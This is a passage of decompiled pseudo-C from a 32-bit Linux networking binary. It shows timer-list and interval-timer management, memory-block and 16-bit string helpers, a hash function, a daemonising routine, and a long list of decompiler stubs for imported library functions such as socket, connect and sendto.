  }
  else if (param_4 < param_2) {
    local_8 = 1;
  }
  else if (param_2 < param_4) {
    local_8 = 0xffffffff;
  }
  else {
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION tvsub @ 0806387e */

void tvsub(int param_1,int param_2,int param_3,int param_4,int *param_5)

{
  param_5[1] = param_2 - param_4;
  if (param_5[1] < 0) {
    param_5[1] = param_5[1] + 1000000;
    param_1 = param_1 + -1;
  }
  *param_5 = param_1 - param_3;
  return;
}



/* FUNCTION insert_timer @ 080638bc */

undefined4 insert_timer(int param_1)

{
  int iVar1;
  int local_8;
  
  if ((timer_list == 0) ||
     (iVar1 = tvcmp(*(undefined4 *)(param_1 + 4),*(undefined4 *)(param_1 + 8),
                    *(undefined4 *)(timer_list + 4),*(undefined4 *)(timer_list + 8)), iVar1 < 1)) {
    *(int *)(param_1 + 0x10) = timer_list;
    timer_list = param_1;
  }
  else {
    local_8 = timer_list;
    while ((*(int *)(local_8 + 0x10) != 0 &&
           (iVar1 = tvcmp(*(undefined4 *)(param_1 + 4),*(undefined4 *)(param_1 + 8),
                          *(undefined4 *)(*(int *)(local_8 + 0x10) + 4),
                          *(undefined4 *)(*(int *)(local_8 + 0x10) + 8)), 0 < iVar1))) {
      local_8 = *(int *)(local_8 + 0x10);
    }
    *(undefined4 *)(param_1 + 0x10) = *(undefined4 *)(local_8 + 0x10);
    *(int *)(local_8 + 0x10) = param_1;
  }
  return 0;
}



/* FUNCTION remove_timer @ 0806396a */

undefined4 remove_timer(int param_1)

{
  int *local_c;
  int *local_8;
  
  local_c = (int *)0x0;
  local_8 = timer_list;
  while( true ) {
    if (local_8 == (int *)0x0) {
      return 0xffffffff;
    }
    if (*local_8 == param_1) break;
    local_c = local_8;
    local_8 = (int *)local_8[4];
  }
  if (local_c == (int *)0x0) {
    timer_list = (int *)local_8[4];
  }
  else {
    local_c[4] = local_8[4];
  }
  free(local_8);
  return 0;
}



/* FUNCTION add_timer @ 080639e2 */

void add_timer(undefined4 *param_1)

{
  uint local_10;
  timeval local_c;
  
  gettimeofday(&local_c,(__timezone_ptr_t)0x0);
  if ((1000000 < local_c.tv_usec) || (local_c.tv_usec < 0)) {
    local_c.tv_usec = 0;
  }
  local_10 = *(uint *)*param_1 / 1000;
  local_c.tv_usec = local_c.tv_usec + (*(uint *)*param_1 % 1000) * 1000;
  if (1000000 < local_c.tv_usec) {
    local_c.tv_usec = local_c.tv_usec + -1000000;
    local_10 = local_10 + 1;
  }
  local_c.tv_sec = local_c.tv_sec + local_10;
  param_1[1] = local_c.tv_sec;
  param_1[2] = local_c.tv_usec;
  insert_timer(param_1);
  return;
}



/* FUNCTION timer_check_timeout @ 08063aba */

int timer_check_timeout(void)

{
  int *piVar1;
  int *__ptr;
  int iVar2;
  int local_24;
  timeval local_14;
  
  gettimeofday(&local_14,(__timezone_ptr_t)0x0);
  if ((1000000 < local_14.tv_usec) || (local_14.tv_usec < 0)) {
    local_14.tv_usec = 0;
  }
  while ((timer_list != (int *)0x0 &&
         (iVar2 = tvcmp(local_14.tv_sec,local_14.tv_usec,timer_list[1],timer_list[2]),
         __ptr = timer_list, -1 < iVar2))) {
    iVar2 = *timer_list;
    piVar1 = timer_list + 3;
    timer_list = (int *)timer_list[4];
    *piVar1 = *piVar1 + -1;
    if (__ptr[3] == 0) {
      free(__ptr);
    }
    else {
      add_timer(__ptr);
    }
    (**(code **)(iVar2 + 8))(*(undefined4 *)(iVar2 + 4));
  }
  if (timer_list == (int *)0x0) {
    local_24 = -1;
  }
  else {
    tvsub(timer_list[1],timer_list[2],local_14.tv_sec,local_14.tv_usec,&local_14);
    local_24 = local_14.tv_sec * 1000 + local_14.tv_usec / 1000;
  }
  return local_24;
}



/* FUNCTION _create_timer @ 08063bea */

undefined4 *
_create_timer(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 *local_c;
  
  local_c = malloc(0x10);
  if (local_c == (undefined4 *)0x0) {
    local_c = (undefined4 *)0x0;
  }
  else {
    *local_c = param_1;
    local_c[1] = param_2;
    local_c[2] = param_3;
    local_c[3] = param_4;
  }
  return local_c;
}



/* FUNCTION destroy_timer @ 08063c3e */

void destroy_timer(void *param_1)

{
  remove_timer(param_1);
  free(param_1);
  return;
}



/* FUNCTION start_timer @ 08063c62 */

undefined4 start_timer(undefined4 param_1,undefined4 param_2)

{
  undefined4 *puVar1;
  undefined4 local_c;
  
  remove_timer(param_1);
  puVar1 = malloc(0x14);
  if (puVar1 == (undefined4 *)0x0) {
    local_c = 0xffffffff;
  }
  else {
    *puVar1 = param_1;
    puVar1[3] = param_2;
    local_c = add_timer(puVar1);
  }
  return local_c;
}



/* FUNCTION stop_timer @ 08063cbd */

void stop_timer(undefined4 param_1)

{
  remove_timer(param_1);
  return;
}



/* FUNCTION single_shot_call_back @ 08063cd3 */

void single_shot_call_back(undefined4 *param_1)

{
  (*(code *)param_1[1])(*param_1);
  destroy_timer(param_1[2]);
  free(param_1);
  return;
}



/* FUNCTION single_shot @ 08063d17 */

void single_shot(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  
  puVar1 = malloc(0xc);
  uVar2 = _create_timer(param_1,param_2,param_3,"call_back");
  *puVar1 = param_2;
  puVar1[1] = param_3;
  puVar1[2] = uVar2;
  start_timer(uVar2,1);
  return;
}



/* FUNCTION sigalarm_handler @ 08063d76 */

void sigalarm_handler(void)

{
  if (itimer_handler != (code *)0x0) {
    (*itimer_handler)(itimer_handler_ctxt);
  }
  signal(0xe,sigalarm_handler);
  return;
}



/* FUNCTION register_itimer @ 08063dac */

undefined4 register_itimer(undefined4 param_1,undefined4 param_2)

{
  itimer_handler_ctxt = param_1;
  itimer_handler = param_2;
  signal(0xe,sigalarm_handler);
  return 0;
}



/* FUNCTION start_itimer @ 08063ddb */

void start_itimer(int param_1,int param_2)

{
  itimerval local_1c;
  
  local_1c.it_interval.tv_sec = param_2 / 1000;
  local_1c.it_interval.tv_usec = param_2 * 1000;
  local_1c.it_value.tv_sec = param_1 / 1000;
  local_1c.it_value.tv_usec = param_1 * 1000;
  signal(0xe,sigalarm_handler);
  setitimer(ITIMER_REAL,&local_1c,(itimerval *)0x0);
  return;
}



/* FUNCTION stop_itimer @ 08063e7e */

void stop_itimer(void)

{
  itimerval local_1c;
  
  bzero(&local_1c,0x10);
  setitimer(ITIMER_REAL,&local_1c,(itimerval *)0x0);
  return;
}



/* FUNCTION get_gate_addr @ 08063eac */

undefined4 get_gate_addr(void)

{
  undefined4 local_14;
  
  return local_14;
}



/* FUNCTION type_create @ 08063eb8 */

void * type_create(int param_1,undefined1 param_2)

{
  int iVar1;
  void *local_14;
  void *local_8;
  
  local_8 = malloc(*(size_t *)(param_1 + 4));
  if (local_8 == (void *)0x0) {
    local_14 = (void *)0x0;
  }
  else {
    if (*(int *)(param_1 + 8) == 0) {
      bzero(local_8,*(size_t *)(param_1 + 4));
    }
    else {
      iVar1 = (**(code **)(param_1 + 8))(local_8,&param_2);
      if (iVar1 < 0) {
        free(local_8);
        local_8 = (void *)0x0;
      }
    }
    local_14 = local_8;
  }
  return local_14;
}



/* FUNCTION type_free @ 08063f44 */

void type_free(int param_1,void *param_2)

{
  if (*(int *)(param_1 + 0xc) != 0) {
    (**(code **)(param_1 + 0xc))(param_2);
  }
  free(param_2);
  return;
}



/* FUNCTION type_copy @ 08063f7a */

undefined4 type_copy(int param_1,void *param_2,void *param_3)

{
  undefined4 local_c;
  
  if (*(int *)(param_1 + 0x10) == 0) {
    memcpy(param_2,param_3,*(size_t *)(param_1 + 4));
    local_c = *(undefined4 *)(param_1 + 4);
  }
  else {
    local_c = (**(code **)(param_1 + 0x10))(param_2,param_3);
  }
  return local_c;
}



/* FUNCTION type_clone @ 08063fcd */

void * type_clone(int param_1,undefined4 param_2)

{
  int iVar1;
  void *local_c;
  void *local_8;
  
  local_8 = malloc(*(size_t *)(param_1 + 4));
  if (local_8 == (void *)0x0) {
    local_c = (void *)0x0;
  }
  else {
    iVar1 = type_copy(param_1,local_8,param_2);
    if (iVar1 < 0) {
      free(local_8);
      local_8 = (void *)0x0;
    }
    local_c = local_8;
  }
  return local_c;
}



/* FUNCTION strlen16bit @ 08064030 */

int strlen16bit(short *param_1)

{
  int local_8;
  
  local_8 = 0;
  while (*param_1 != 0) {
    local_8 = local_8 + 1;
    param_1 = param_1 + 1;
  }
  return local_8;
}



/* FUNCTION strcpy16bit @ 08064056 */

short * strcpy16bit(short *param_1,short *param_2)

{
  short *local_8;
  
  local_8 = param_1;
  while (*param_2 != 0) {
    *local_8 = *param_2;
    local_8 = local_8 + 1;
    param_2 = param_2 + 1;
  }
  *local_8 = 0;
  return param_1;
}



/* FUNCTION strcmp16bit @ 08064096 */

int strcmp16bit(ushort *param_1,ushort *param_2)

{
  for (; ((*param_1 != 0 && (*param_2 != 0)) && (*param_1 == *param_2)); param_1 = param_1 + 1) {
    param_2 = param_2 + 1;
  }
  return (uint)*param_1 - (uint)*param_2;
}



/* FUNCTION strdup16bit @ 080640d7 */

void * strdup16bit(undefined4 param_1)

{
  int iVar1;
  void *local_10;
  
  iVar1 = strlen16bit(param_1);
  local_10 = malloc(iVar1 * 2 + 2);
  if (local_10 == (void *)0x0) {
    local_10 = (void *)0x0;
  }
  else {
    strcpy16bit(local_10,param_1);
  }
  return local_10;
}



/* FUNCTION strto16bit @ 0806412b */

int strto16bit(short *param_1,char *param_2)

{
  int local_8;
  
  local_8 = 0;
  for (; *param_2 != '\0'; param_2 = param_2 + 1) {
    *param_1 = (short)*param_2;
    param_1 = param_1 + 1;
    local_8 = local_8 + 1;
  }
  *param_1 = 0;
  return local_8;
}



/* FUNCTION qnstrcmp @ 0806416c */

int qnstrcmp(char *param_1,uint param_2,char *param_3,uint param_4)

{
  int iVar1;
  int local_10;
  
  if (param_2 == param_4) {
    if (param_2 == 0) {
      local_10 = -1;
    }
    else {
      if ((*param_1 == *param_3) && (param_1[param_2 - 1] == param_3[param_2 - 1])) {
        if (param_2 < 3) {
          return 0;
        }
        if (param_1[param_2 >> 1] == param_3[param_2 >> 1]) {
          iVar1 = strncmp(param_1 + 1,param_3 + 1,param_2 - 2);
          return iVar1;
        }
      }
      local_10 = -1;
    }
  }
  else {
    local_10 = param_2 - param_4;
  }
  return local_10;
}



/* FUNCTION memblk_alloc @ 0806421e */

undefined4 * memblk_alloc(undefined4 *param_1,int param_2)

{
  uint uVar1;
  size_t __size;
  undefined4 *local_14;
  undefined4 *local_c;
  undefined4 *local_8;
  
  if (param_1 == (undefined4 *)0x0) {
    local_14 = (undefined4 *)0x0;
  }
  else {
    local_8 = (undefined4 *)*param_1;
    uVar1 = param_2 + 3U & 0xfffffffc;
    if (0xfff8 < uVar1) {
      dlog(0,"memblk_alloc","utils.c",0x6d,"requested block size exceeds the maximun limit(%d): %d",
           0xfff8,uVar1);
                    /* WARNING: Subroutine does not return */
      abort();
    }
    for (; (local_8 != (undefined4 *)0x0 && ((uint)local_8[2] < uVar1));
        local_8 = (undefined4 *)*local_8) {
    }
    if (local_8 == (undefined4 *)0x0) {
      __size = calc_blksize(uVar1 + 8);
      local_c = malloc(__size);
      if (local_c == (undefined4 *)0x0) {
        return (undefined4 *)0x0;
      }
      bzero(local_c,__size);
      *local_c = *param_1;
      *param_1 = local_c;
      local_c[1] = __size - 8;
      local_c[2] = local_c[1] - uVar1;
    }
    else {
      local_c = (undefined4 *)((local_8[1] - local_8[2]) + (int)local_8);
      local_8[2] = local_8[2] - uVar1;
    }
    local_c = local_c + 3;
    local_14 = local_c;
  }
  return local_14;
}



/* FUNCTION calc_blksize @ 08064353 */

int calc_blksize(uint param_1)

{
  byte bVar1;
  
  bVar1 = 0xc;
  for (param_1 = param_1 >> 0xc; param_1 != 0; param_1 = param_1 >> 1) {
    bVar1 = bVar1 + 1;
  }
  return 1 << (bVar1 & 0x1f);
}



/* FUNCTION memblk_free @ 08064382 */

void memblk_free(undefined4 *param_1)

{
  undefined4 *puVar1;
  undefined4 *local_8;
  
  local_8 = (undefined4 *)*param_1;
  *param_1 = 0;
  while (local_8 != (undefined4 *)0x0) {
    puVar1 = (undefined4 *)*local_8;
    free(local_8);
    local_8 = puVar1;
  }
  return;
}



/* FUNCTION r5_hash @ 080643d1 */

int r5_hash(char *param_1,int param_2)

{
  int local_8;
  
  local_8 = 0;
  while ((*param_1 != '\0' && (param_2 = param_2 + -1, param_2 != -1))) {
    local_8 = (local_8 + *param_1 * 0x10 + (int)(*param_1 >> 4)) * 0xb;
    param_1 = param_1 + 1;
  }
  return local_8;
}



/* FUNCTION kdaemon @ 0806442c */

undefined4 kdaemon(int param_1,int param_2)

{
  __pid_t _Var1;
  int __fd;
  undefined4 local_c;
  
  _Var1 = fork();
  if (_Var1 == -1) {
    local_c = 0xffffffff;
  }
  else {
    if (_Var1 != 0) {
                    /* WARNING: Subroutine does not return */
      exit(0);
    }
    _Var1 = setsid();
    if (_Var1 == -1) {
      local_c = 0xffffffff;
    }
    else {
      if (param_1 == 0) {
        chdir("/");
      }
      if (param_2 == 0) {
        __fd = open("/dev/null",2,0);
        if (__fd == -1) {
          return 0xffffffff;
        }
        dup2(__fd,0);
        dup2(__fd,1);
        dup2(__fd,2);
      }
      local_c = 0;
    }
  }
  return local_c;
}



/* FUNCTION __libc_csu_fini @ 08064500 */

void __libc_csu_fini(void)

{
  return;
}



/* FUNCTION __libc_csu_init @ 08064510 */

/* WARNING: Function: __i686.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */
/* WARNING: Removing unreachable block (ram,0x08064546) */
/* WARNING: Removing unreachable block (ram,0x08064550) */

void __libc_csu_init(void)

{
  EVP_PKEY_CTX *in_stack_ffffffd4;
  
  _init(in_stack_ffffffd4);
  return;
}



/* FUNCTION __i686.get_pc_thunk.bx @ 08064579 */

/* WARNING: This is an inlined function */

void __i686_get_pc_thunk_bx(void)

{
  return;
}



/* FUNCTION atexit @ 08064580 */

/* WARNING: Function: __i686.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

int atexit(__func *__func)

{
  undefined4 uVar1;
  int iVar2;
  
  uVar1 = 0;
  if (PTR___dso_handle_080670e0 != (undefined *)0x0) {
    uVar1 = *(undefined4 *)PTR___dso_handle_080670e0;
  }
  iVar2 = __cxa_atexit(__func,0,uVar1);
  return iVar2;
}



/* FUNCTION fstat @ 080645c0 */

/* WARNING: Function: __i686.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

int fstat(int __fd,stat *__buf)

{
  int iVar1;
  
  iVar1 = __fxstat(3,__fd,__buf);
  return iVar1;
}



/* FUNCTION __do_global_ctors_aux @ 08064600 */

void __do_global_ctors_aux(void)

{
  code *pcVar1;
  undefined4 *puVar2;
  
  puVar2 = &__CTOR_LIST__;
  pcVar1 = __CTOR_LIST__;
  while (pcVar1 != (code *)0xffffffff) {
    puVar2 = puVar2 + -1;
    (*pcVar1)();
    pcVar1 = (code *)*puVar2;
  }
  return;
}



/* FUNCTION _fini @ 08064628 */

void _fini(void)

{
  __do_global_dtors_aux();
  return;
}



/* FUNCTION abort @ 0806d000 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void abort(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* abort@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __errno_location @ 0806d004 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int * __errno_location(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __errno_location@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION inet_ntop @ 0806d008 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * inet_ntop(int __af,void *__cp,char *__buf,socklen_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* inet_ntop@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION sprintf @ 0806d00c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int sprintf(char *__s,char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION srand @ 0806d010 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void srand(uint __seed)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* srand@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION open @ 0806d014 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int open(char *__file,int __oflag,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* open@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION connect @ 0806d018 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* connect@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mmap @ 0806d01c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * mmap(void *__addr,size_t __len,int __prot,int __flags,int __fd,__off_t __offset)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mmap@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION getpid @ 0806d020 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t getpid(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getpid@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strerror @ 0806d024 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strerror(int __errnum)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strerror@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION getsockname @ 0806d028 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getsockname(int __fd,sockaddr *__addr,socklen_t *__len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getsockname@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __cxa_atexit @ 0806d02c */

/* WARNING: Control flow encountered bad instruction data */

void __cxa_atexit(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __cxa_atexit@@GLIBC_2.1.3 */
  halt_baddata();
}



/* FUNCTION memcmp @ 0806d030 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int memcmp(void *__s1,void *__s2,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* memcmp@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION random @ 0806d034 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long random(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* random@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION signal @ 0806d038 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__sighandler_t signal(int __sig,__sighandler_t __handler)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* signal@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __gmon_start__ @ 0806d03c */

/* WARNING: Control flow encountered bad instruction data */

void __gmon_start__(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}



/* FUNCTION realloc @ 0806d040 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * realloc(void *__ptr,size_t __size)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* realloc@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION localtime @ 0806d044 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

tm * localtime(time_t *__timer)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* localtime@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strchr @ 0806d048 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strchr(char *__s,int __c)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strchr@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION vsnprintf @ 0806d04c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int vsnprintf(char *__s,size_t __maxlen,char *__format,__gnuc_va_list __arg)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* vsnprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION recv @ 0806d050 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recv(int __fd,void *__buf,size_t __n,int __flags)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* recv@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION getenv @ 0806d054 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * getenv(char *__name)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getenv@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION calloc @ 0806d058 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * calloc(size_t __nmemb,size_t __size)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* calloc@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strncpy @ 0806d05c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strncpy(char *__dest,char *__src,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strncpy@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION write @ 0806d060 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t write(int __fd,void *__buf,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* write@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION sendto @ 0806d064 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sendto@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION listen @ 0806d068 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int listen(int __fd,int __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* listen@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION sendmsg @ 0806d06c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t sendmsg(int __fd,msghdr *__message,int __flags)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sendmsg@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fgets @ 0806d070 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * fgets(char *__s,int __n,FILE *__stream)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fgets@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION memset @ 0806d074 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * memset(void *__s,int __c,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* memset@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION setitimer @ 0806d078 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setitimer(__itimer_which_t __which,itimerval *__new,itimerval *__old)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* setitimer@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION setsid @ 0806d07c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t setsid(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* setsid@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __libc_start_main @ 0806d080 */

/* WARNING: Control flow encountered bad instruction data */

void __libc_start_main(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __libc_start_main@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION htons @ 0806d084 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t htons(uint16_t __hostshort)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* htons@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION read @ 0806d088 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* read@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION perror @ 0806d08c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void perror(char *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* perror@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION gettimeofday @ 0806d090 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int gettimeofday(timeval *__tv,__timezone_ptr_t __tz)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* gettimeofday@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strtol @ 0806d094 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long strtol(char *__nptr,char **__endptr,int __base)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strtol@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION free @ 0806d098 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void free(void *__ptr)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* free@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION accept @ 0806d09c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int accept(int __fd,sockaddr *__addr,socklen_t *__addr_len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* accept@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION ioctl @ 0806d0a0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int ioctl(int __fd,ulong __request,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* ioctl@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION socket @ 0806d0a4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int socket(int __domain,int __type,int __protocol)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* socket@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION dup2 @ 0806d0a8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int dup2(int __fd,int __fd2)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* dup2@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __ctype_b_loc @ 0806d0ac */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ushort ** __ctype_b_loc(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __ctype_b_loc@@GLIBC_2.3 */
  halt_baddata();
}



/* FUNCTION inet_aton @ 0806d0b0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int inet_aton(char *__cp,in_addr *__inp)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* inet_aton@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fclose @ 0806d0b4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fclose(FILE *__stream)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fclose@@GLIBC_2.1 */
  halt_baddata();
}



/* FUNCTION ntohs @ 0806d0b8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t ntohs(uint16_t __netshort)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* ntohs@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fsync @ 0806d0bc */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fsync(int __fd)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fsync@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION memcpy @ 0806d0c0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

